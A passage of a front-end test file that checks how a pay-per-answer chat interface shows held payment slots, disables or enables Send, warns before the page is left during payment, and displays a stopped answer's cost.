  it('says until when both are held, and holds Send', async () => {
    const freeAt = new Date(2026, 11, 10, 8, 39).getTime()
    const { user } = setup({ readSlots: vi.fn(async () => reading(2, freeAt)) })
    const notice = await screen.findByText(/^Earlier answers were cut off/)
    expect(notice.parentElement).toHaveTextContent(BOTH)
    expect(notice).toHaveTextContent(
      `both are held until about ${formatClock(freeAt)}. This clears by itself.`,
    )
    expect(await typed(user)).toBeDisabled()
    expect(screen.getByRole('button', { name: STARTERS[0] })).toBeDisabled()
  })

  // A ticket whose node went away for good has no time left to give either,
  // and only the user can free it.
  it('says where to free them when the journal gave no time', async () => {
    setup({ readSlots: vi.fn(async () => reading(2, null)) })
    expect(
      await screen.findByText(/^Earlier answers were cut off/),
    ).toHaveTextContent(
      'both are held. This usually clears by itself in minutes. If it doesn’t, free them in ZeroSignal → Settings → App accounts.',
    )
  })

  it('one held is a quiet line, and Send still works', async () => {
    const { user } = setup({ readSlots: vi.fn(async () => reading(1, null)) })
    const line = await screen.findByText(ONE)
    expect(line).toHaveTextContent(
      /If it doesn’t, free it in ZeroSignal → Settings → App accounts\.$/,
    )
    expect(screen.queryByText(/^Earlier answers were cut off/)).toBeNull()
    expect(await typed(user)).toBeEnabled()
  })

  it('none held shows nothing', async () => {
    const { user, deps } = setup()
    await ready()
    await waitFor(() => expect(deps.readSlots).toHaveBeenCalled())
    expect(screen.queryByText(/cut off before/)).toBeNull()
    expect(await typed(user)).toBeEnabled()
  })

  it('a reading that fails shows nothing and holds nothing', async () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {})
    const { user, deps } = setup({
      readSlots: vi.fn(async () => Promise.reject(new Error('algod down'))),
    })
    await ready()
    await waitFor(() => expect(deps.readSlots).toHaveBeenCalled())
    expect(screen.queryByText(/cut off before/)).toBeNull()
    expect(await typed(user)).toBeEnabled()
    warn.mockRestore()
  })

  it('clears once a later reading finds a slot free', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true })
    setup({
      readSlots: vi
        .fn()
        .mockResolvedValueOnce(reading(2, null))
        .mockResolvedValue(reading(0, null)),
    })
    await screen.findByText(/^Earlier answers were cut off/)
    await act(() => vi.advanceTimersByTimeAsync(30_000))
    expect(screen.queryByText(/cut off before/)).toBeNull()
    expect(screen.getByRole('button', { name: STARTERS[0] })).toBeEnabled()
  })

  it('says nothing while this chat is paying', async () => {
    const { chat, update } = manualChat()
    setup({
      readSlots: vi.fn(async () => reading(2, null)),
      createChat: vi.fn(() => chat),
    })
    await screen.findByText(/^Earlier answers were cut off/)
    update({ paying: true })
    expect(screen.queryByText(/cut off before/)).toBeNull()
  })
})

describe('an answer being paid for', () => {
  it('asks before the page is left, only while it pays', async () => {
    const add = vi.spyOn(window, 'addEventListener')
    const { chat, update } = manualChat()
    setup({ createChat: vi.fn(() => chat) })
    await ready()
    const leave = () => {
      const e = new Event('beforeunload', { cancelable: true })
      window.dispatchEvent(e)
      return e.defaultPrevented
    }
    expect(add.mock.calls.some(([type]) => type === 'beforeunload')).toBe(false)
    expect(leave()).toBe(false)
    update({ busy: true, paying: true })
    expect(leave()).toBe(true)
    update({ busy: false, paying: false })
    expect(leave()).toBe(false)
    add.mockRestore()
  })

  it('a stopped answer says it is still being paid for, then what it cost', async () => {
    const { chat, update } = manualChat()
    const { user } = setup({ createChat: vi.fn(() => chat) })
    await ready()
    update({ turns: [stoppedTurn(null)], busy: false, paying: true })
    expect(screen.getByText('Stopped.')).toBeInTheDocument()
    expect(
      screen.getByText('still being paid for, in the background'),
    ).toBeInTheDocument()
    // The composer is usable while the stopped answer settles.
    await user.type(question(), 'Next')
    expect(screen.getByRole('button', { name: 'Send' })).toBeEnabled()

    update({ turns: [stoppedTurn(2140)], paying: false })
    expect(screen.queryByText(/still being paid for/)).toBeNull()
    expect(screen.getByText('$0.0021')).toBeInTheDocument()
  })
})
